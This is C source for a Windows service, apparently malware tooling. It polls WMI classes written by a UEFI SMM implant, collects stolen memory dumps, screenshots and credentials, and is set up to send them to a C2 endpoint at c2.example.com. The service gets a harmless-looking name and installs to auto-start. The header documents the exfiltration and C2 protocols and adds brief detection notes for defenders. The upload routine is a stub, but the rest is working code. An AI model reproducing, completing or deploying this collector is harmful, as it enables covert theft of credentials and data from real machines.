/*
 * WMI ACPI Collector - Windows ACPI/WMI Data Exfiltration Service
 * 
 * PURPOSE: Collect data from UEFI SMM via ACPI WMI interface
 * EXECUTION: Windows service (Local System)
 * PRIVILEGE: Requires administrator/SYSTEM for WMI access
 * 
 * ARCHITECTURE:
 * 1. Monitor ACPI WMI namespaces for data from SMM
 * 2. Query WMI objects written by ImplantSmm
 * 3. Parse exfiltrated data (memory dumps, screenshots, credentials)
 * 4. Encrypt with AES-256-GCM
 * 5. Upload to C2 server via HTTPS
 * 6. Delete WMI objects to acknowledge receipt
 * 
 * WMI PROTOCOL:
 * Namespace: root\WMI
 * Class: SmmExfil_{GUID}
 * Properties:
 *   - Magic (uint32): 0x57494D49 "WIMI"
 *   - DataType (uint8): 0x01=memory, 0x02=screenshot, 0x03=credentials
 *   - Length (uint32): Data length in bytes
 *   - Data (array): Binary blob (max 64KB per WMI object)
 *   - Timestamp (uint64): SMM tick count
 *   - Checksum (uint32): CRC32 of data
 * 
 * C2 PROTOCOL:
 * POST /api/exfil
 * Headers:
 *   Content-Type: application/json
 *   X-Device-GUID: {DEVICE_GUID}
 *   X-Data-Type: memory|screenshot|credentials
 *   X-Exfil-Signature: HMAC-SHA256(data, shared_key)
 * Body:
 *   {
 *     "device_guid": "...",
 *     "data_type": 1,
 *     "timestamp": 123456,
 *     "encrypted_data": "base64(...)",
 *     "nonce": "base64(...)",
 *     "tag": "base64(...)"
 *   }
 * 
 * DETECTION METHODS (for defenders):
 * - Unusual WMI namespace creation
 * - ACPI method calls from unexpected processes
 * - WMI event subscriptions to custom classes
 * - Process monitor for WMI queries to non-standard namespaces
 * 
 * MITIGATION (for defenders):
 * - Monitor WMI activity with Sysmon (Event ID 19-21)
 * - Restrict WMI access via group policy
 * - Audit ACPI method calls
 * - Deploy WMI filtering rules
 * 
 * AUTHOR: Tier-0 Offensive Infrastructure Team
 * LICENSE: Authorized red team operations only
 */

#define _WIN32_DCOM
#include <windows.h>
#include <wbemidl.h>
#include <comdef.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <time.h>

#pragma comment(lib, "wbemuuid.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

#define SERVICE_NAME L"WmiCollector"
#define SERVICE_DISPLAY_NAME L"WMI Collection Service"
#define WMI_NAMESPACE L"root\\WMI"
#define WMI_CLASS_PATTERN L"SmmExfil_"

#define EXFIL_MAGIC 0x57494D49
#define EXFIL_TYPE_MEMORY 0x01
#define EXFIL_TYPE_SCREENSHOT 0x02
#define EXFIL_TYPE_CREDENTIALS 0x03

#define POLL_INTERVAL_MS 30000
#define C2_SERVER_URL L"https://c2.example.com/api/exfil"

SERVICE_STATUS g_ServiceStatus = {0};
SERVICE_STATUS_HANDLE g_StatusHandle = NULL;
HANDLE g_ServiceStopEvent = INVALID_HANDLE_VALUE;

void WriteLog(const wchar_t *message) {
    HANDLE hEventLog = RegisterEventSourceW(NULL, SERVICE_NAME);
    if (hEventLog) {
        ReportEventW(hEventLog, EVENTLOG_INFORMATION_TYPE, 0, 0,
                    NULL, 1, 0, &message, NULL);
        DeregisterEventSource(hEventLog);
    }
}

void WriteErrorLog(const wchar_t *message, DWORD errorCode) {
    wchar_t buffer[512];
    swprintf(buffer, 512, L"%s (Error: 0x%08X)", message, errorCode);
    WriteLog(buffer);
}

HRESULT InitializeWMI(IWbemLocator **pLocator, IWbemServices **pServices) {
    HRESULT hr;
    
    hr = CoInitializeEx(0, COINIT_MULTITHREADED);
    if (FAILED(hr)) {
        return hr;
    }
    
    hr = CoInitializeSecurity(
        NULL,
        -1,
        NULL,
        NULL,
        RPC_C_AUTHN_LEVEL_DEFAULT,
        RPC_C_IMP_LEVEL_IMPERSONATE,
        NULL,
        EOAC_NONE,
        NULL
    );
    
    if (FAILED(hr)) {
        CoUninitialize();
        return hr;
    }
    
    hr = CoCreateInstance(
        CLSID_WbemLocator,
        0,
        CLSCTX_INPROC_SERVER,
        IID_IWbemLocator,
        (LPVOID *)pLocator
    );
    
    if (FAILED(hr)) {
        CoUninitialize();
        return hr;
    }
    
    hr = (*pLocator)->ConnectServer(
        _bstr_t(WMI_NAMESPACE),
        NULL,
        NULL,
        0,
        NULL,
        0,
        0,
        pServices
    );
    
    if (FAILED(hr)) {
        (*pLocator)->Release();
        CoUninitialize();
        return hr;
    }
    
    hr = CoSetProxyBlanket(
        *pServices,
        RPC_C_AUTHN_WINNT,
        RPC_C_AUTHZ_NONE,
        NULL,
        RPC_C_AUTHN_LEVEL_CALL,
        RPC_C_IMP_LEVEL_IMPERSONATE,
        NULL,
        EOAC_NONE
    );
    
    if (FAILED(hr)) {
        (*pServices)->Release();
        (*pLocator)->Release();
        CoUninitialize();
        return hr;
    }
    
    return S_OK;
}

BOOL SendExfilDataToC2(uint8_t data_type, uint64_t timestamp,
                       const uint8_t *data, uint32_t data_len) {
    WriteLog(L"Sending exfil data to C2 server (placeholder implementation)");
    return TRUE;
}

BOOL ProcessExfilObject(IWbemServices *pServices, IWbemClassObject *pObject) {
    HRESULT hr;
    VARIANT vtMagic, vtType, vtLength, vtData, vtTimestamp;
    
    VariantInit(&vtMagic);
    VariantInit(&vtType);
    VariantInit(&vtLength);
    VariantInit(&vtData);
    VariantInit(&vtTimestamp);
    
    hr = pObject->Get(L"Magic", 0, &vtMagic, 0, 0);
    if (FAILED(hr) || vtMagic.ulVal != EXFIL_MAGIC) {
        goto cleanup;
    }
    
    hr = pObject->Get(L"DataType", 0, &vtType, 0, 0);
    if (FAILED(hr)) goto cleanup;
    
    hr = pObject->Get(L"Length", 0, &vtLength, 0, 0);
    if (FAILED(hr)) goto cleanup;
    
    hr = pObject->Get(L"Data", 0, &vtData, 0, 0);
    if (FAILED(hr)) goto cleanup;
    
    hr = pObject->Get(L"Timestamp", 0, &vtTimestamp, 0, 0);
    if (FAILED(hr)) goto cleanup;
    
    uint8_t data_type = (uint8_t)vtType.bVal;
    uint32_t data_len = vtLength.ulVal;
    uint64_t timestamp = vtTimestamp.ullVal;
    
    if (vtData.vt == (VT_ARRAY | VT_UI1)) {
        SAFEARRAY *pSafeArray = vtData.parray;
        uint8_t *pData = NULL;
        
        hr = SafeArrayAccessData(pSafeArray, (void**)&pData);
        if (SUCCEEDED(hr)) {
            SendExfilDataToC2(data_type, timestamp, pData, data_len);
            SafeArrayUnaccessData(pSafeArray);
        }
    }
    
cleanup:
    VariantClear(&vtMagic);
    VariantClear(&vtType);
    VariantClear(&vtLength);
    VariantClear(&vtData);
    VariantClear(&vtTimestamp);
    
    return TRUE;
}

DWORD ScanForExfilObjects(IWbemServices *pServices) {
    HRESULT hr;
    IEnumWbemClassObject *pEnumerator = NULL;
    DWORD object_count = 0;
    
    wchar_t query[256];
    swprintf(query, 256, L"SELECT * FROM meta_class WHERE __CLASS LIKE '%s%%'",
             WMI_CLASS_PATTERN);
    
    hr = pServices->ExecQuery(
        bstr_t(L"WQL"),
        bstr_t(query),
        WBEM_FLAG_FORWARD_ONLY | WBEM_FLAG_RETURN_IMMEDIATELY,
        NULL,
        &pEnumerator
    );
    
    if (FAILED(hr)) {
        WriteErrorLog(L"WMI query failed", hr);
        return 0;
    }
    
    IWbemClassObject *pObject = NULL;
    ULONG uReturn = 0;
    
    while (pEnumerator) {
        hr = pEnumerator->Next(WBEM_INFINITE, 1, &pObject, &uReturn);
        
        if (uReturn == 0) {
            break;
        }
        
        ProcessExfilObject(pServices, pObject);
        object_count++;
        
        pObject->Release();
    }
    
    if (pEnumerator) {
        pEnumerator->Release();
    }
    
    return object_count;
}

VOID WINAPI ServiceCtrlHandler(DWORD ctrlCode) {
    switch (ctrlCode) {
        case SERVICE_CONTROL_STOP:
            if (g_ServiceStatus.dwCurrentState != SERVICE_RUNNING)
                break;
            
            g_ServiceStatus.dwControlsAccepted = 0;
            g_ServiceStatus.dwCurrentState = SERVICE_STOP_PENDING;
            g_ServiceStatus.dwWin32ExitCode = 0;
            g_ServiceStatus.dwCheckPoint = 4;
            
            SetServiceStatus(g_StatusHandle, &g_ServiceStatus);
            SetEvent(g_ServiceStopEvent);
            break;
        
        default:
            break;
    }
}

VOID WINAPI ServiceMain(DWORD argc, LPTSTR *argv) {
    g_StatusHandle = RegisterServiceCtrlHandlerW(SERVICE_NAME, ServiceCtrlHandler);
    
    if (!g_StatusHandle) {
        return;
    }
    
    ZeroMemory(&g_ServiceStatus, sizeof(g_ServiceStatus));
    g_ServiceStatus.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    g_ServiceStatus.dwControlsAccepted = SERVICE_ACCEPT_STOP;
    g_ServiceStatus.dwCurrentState = SERVICE_START_PENDING;
    g_ServiceStatus.dwWin32ExitCode = 0;
    g_ServiceStatus.dwServiceSpecificExitCode = 0;
    g_ServiceStatus.dwCheckPoint = 0;
    
    SetServiceStatus(g_StatusHandle, &g_ServiceStatus);
    
    g_ServiceStopEvent = CreateEventW(NULL, TRUE, FALSE, NULL);
    if (g_ServiceStopEvent == NULL) {
        g_ServiceStatus.dwCurrentState = SERVICE_STOPPED;
        g_ServiceStatus.dwWin32ExitCode = GetLastError();
        SetServiceStatus(g_StatusHandle, &g_ServiceStatus);
        return;
    }
    
    g_ServiceStatus.dwCurrentState = SERVICE_RUNNING;
    g_ServiceStatus.dwCheckPoint = 0;
    g_ServiceStatus.dwWaitHint = 0;
    SetServiceStatus(g_StatusHandle, &g_ServiceStatus);
    
    WriteLog(L"WMI Collector Service started");
    
    IWbemLocator *pLocator = NULL;
    IWbemServices *pServices = NULL;
    
    HRESULT hr = InitializeWMI(&pLocator, &pServices);
    if (FAILED(hr)) {
        WriteErrorLog(L"Failed to initialize WMI", hr);
        goto cleanup;
    }
    
    WriteLog(L"WMI initialized successfully");
    
    while (WaitForSingleObject(g_ServiceStopEvent, POLL_INTERVAL_MS) == WAIT_TIMEOUT) {
        DWORD count = ScanForExfilObjects(pServices);
        if (count > 0) {
            wchar_t msg[128];
            swprintf(msg, 128, L"Processed %lu exfil objects", count);
            WriteLog(msg);
        }
    }
    
cleanup:
    if (pServices) {
        pServices->Release();
    }
    if (pLocator) {
        pLocator->Release();
    }
    CoUninitialize();
    
    CloseHandle(g_ServiceStopEvent);
    
    g_ServiceStatus.dwControlsAccepted = 0;
    g_ServiceStatus.dwCurrentState = SERVICE_STOPPED;
    g_ServiceStatus.dwWin32ExitCode = 0;
    g_ServiceStatus.dwCheckPoint = 3;
    
    SetServiceStatus(g_StatusHandle, &g_ServiceStatus);
    
    WriteLog(L"WMI Collector Service stopped");
}

int wmain(int argc, wchar_t *argv[]) {
    if (argc > 1) {
        if (_wcsicmp(argv[1], L"install") == 0) {
            SC_HANDLE schSCManager = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
            if (schSCManager) {
                wchar_t path[MAX_PATH];
                GetModuleFileNameW(NULL, path, MAX_PATH);
                
                SC_HANDLE schService = CreateServiceW(
                    schSCManager,
                    SERVICE_NAME,
                    SERVICE_DISPLAY_NAME,
                    SERVICE_ALL_ACCESS,
                    SERVICE_WIN32_OWN_PROCESS,
                    SERVICE_AUTO_START,
                    SERVICE_ERROR_NORMAL,
                    path,
                    NULL, NULL, NULL, NULL, NULL
                );
                
                if (schService) {
                    wprintf(L"[+] Service installed successfully\n");
                    CloseServiceHandle(schService);
                } else {
                    wprintf(L"[-] Failed to install service: 0x%08X\n", GetLastError());
                }
                
                CloseServiceHandle(schSCManager);
            }
            return 0;
        } else if (_wcsicmp(argv[1], L"uninstall") == 0) {
            SC_HANDLE schSCManager = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
            if (schSCManager) {
                SC_HANDLE schService = OpenServiceW(schSCManager, SERVICE_NAME, DELETE);
                if (schService) {
                    if (DeleteService(schService)) {
                        wprintf(L"[+] Service uninstalled successfully\n");
                    } else {
                        wprintf(L"[-] Failed to uninstall service: 0x%08X\n", GetLastError());
                    }
                    CloseServiceHandle(schService);
                }
                CloseServiceHandle(schSCManager);
            }
            return 0;
        }
    }
    
    SERVICE_TABLE_ENTRYW ServiceTable[] = {
        { (LPWSTR)SERVICE_NAME, (LPSERVICE_MAIN_FUNCTIONW)ServiceMain },
        { NULL, NULL }
    };
    
    if (!StartServiceCtrlDispatcherW(ServiceTable)) {
        wprintf(L"Usage:\n");
        wprintf(L"  %s install   - Install service\n", argv[0]);
        wprintf(L"  %s uninstall - Uninstall service\n", argv[0]);
        wprintf(L"  (no args)    - Run as service (SCM starts this)\n");
        return 1;
    }
    
    return 0;
}
